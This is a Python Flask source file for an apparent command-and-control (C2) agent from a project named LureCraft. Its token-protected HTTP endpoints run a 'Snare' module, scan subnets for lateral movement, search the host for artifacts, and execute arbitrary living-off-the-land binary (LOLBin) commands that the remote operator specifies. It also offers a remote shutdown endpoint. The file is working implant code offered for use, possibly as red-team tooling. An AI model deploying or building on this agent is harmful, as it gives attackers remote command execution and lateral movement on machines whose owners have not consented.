from flask import Flask, jsonify, request
import threading
import json
from waitress import serve
from functools import wraps
import ssl
import os
import sys
import subprocess
import platform

from LureCraft.snare.snare import Snare
from LureCraft.lateral_movement.scanner import NetworkScanner
from LureCraft.lateral_movement.artifact_finder import ArtifactFinder
from lolbins_engine import LOLBinsEngine

app = Flask(__name__)
try:
    lolbins_engine = LOLBinsEngine()
except FileNotFoundError:
    print("[!] lolbins_recipes.json not found. LOLBins execution will not be available.")
    lolbins_engine = None

# This would be a secret token configured on the agent
C2_TOKEN = "your-secret-token"

def token_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        token = None
        if 'Authorization' in request.headers:
            token = request.headers['Authorization'].replace('Bearer ', '')

        if not token or token != C2_TOKEN:
            return jsonify({'message': 'Token is missing or invalid!'}), 401

        return f(*args, **kwargs)
    return decorated

def run_in_background(target, *args, **kwargs):
    """Helper to run a function in a background thread."""
    thread = threading.Thread(target=target, args=args, kwargs=kwargs)
    thread.daemon = True
    thread.start()
    return thread

@app.route('/commands/run_snare', methods=['POST'])
@token_required
def run_snare():
    """Endpoint to run the Snare module."""
    snare = Snare(dev_mode=True)
    snare.run_checks()
    return jsonify(json.loads(snare.to_json()))

@app.route('/commands/scan_network', methods=['POST'])
@token_required
def scan_network():
    """Endpoint to run the network scanner."""
    data = request.get_json()
    if not data or 'subnet' not in data:
        return jsonify({"error": "Subnet not provided"}), 400

    scanner = NetworkScanner()
    results = scanner.scan_subnet(data['subnet'])
    return jsonify(results)

@app.route('/commands/find_artifacts', methods=['POST'])
@token_required
def find_artifacts():
    """Endpoint to run the artifact finder."""
    finder = ArtifactFinder()
    finder.find_all()
    return jsonify(json.loads(finder.to_json()))

@app.route('/commands/execute_lolbin', methods=['POST'])
@token_required
def execute_lolbin():
    """Endpoint to execute a LOLBin command."""
    if not lolbins_engine:
        return jsonify({"error": "LOLBins engine is not available."}), 503

    data = request.get_json()
    if not data or 'lolbin_name' not in data or 'params' not in data:
        return jsonify({"error": "Missing lolbin_name or params in request."}), 400

    try:
        command = lolbins_engine.generate_command(data['lolbin_name'], data['params'])
        result = lolbins_engine.execute_command(command)
        return jsonify(result)
    except (ValueError, FileNotFoundError) as e:
        return jsonify({"error": str(e)}), 400
    except Exception as e:
        return jsonify({"error": f"An unexpected error occurred: {str(e)}"}), 500

@app.route('/c2/shutdown', methods=['POST'])
@token_required
def shutdown():
    """Endpoint to shut down the agent."""
    def do_shutdown():
        # This is a simplified shutdown. A real agent might need to clean up resources.
        print("[!] Agent shutting down...")
        os._exit(0)

    # Use a thread to avoid blocking the response
    threading.Thread(target=do_shutdown).start()
    return jsonify({"message": "Agent shutdown initiated."})

def start_agent(host='0.0.0.0', port=8888, token=None, use_tls=False):
    """Starts the C2 agent server using Waitress with optional TLS."""
    global C2_TOKEN
    if token:
        C2_TOKEN = token

    protocol = "https" if use_tls else "http"
    print(f"[*] Starting C2 agent on {protocol}://{host}:{port}")

    if use_tls:
        cert_path = 'cert.pem'
        key_path = 'key.pem'
        if not os.path.exists(cert_path) or not os.path.exists(key_path):
            print(f"[!] TLS enabled, but '{cert_path}' or '{key_path}' not found.")
            print("[!] Please generate the cert and key files to use TLS.")
            return
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        context.load_cert_chain(cert_path, key_path)
        serve(app, host=host, port=port, ssl_context=context)
    else:
        serve(app, host=host, port=port)

if __name__ == '__main__':
    import argparse
    parser = argparse.ArgumentParser(description="C2 Agent")
    parser.add_argument('--host', default='0.0.0.0', help='Host to bind the agent to.')
    parser.add_argument('--port', type=int, default=8888, help='Port to run the agent on.')
    parser.add_argument('--token', default='your-secret-token', help='Authentication token for the C2.')
    parser.add_argument('--tls', action='store_true', help='Enable TLS for the C2 server.')
    args = parser.parse_args()

    start_agent(host=args.host, port=args.port, token=args.token, use_tls=args.tls)
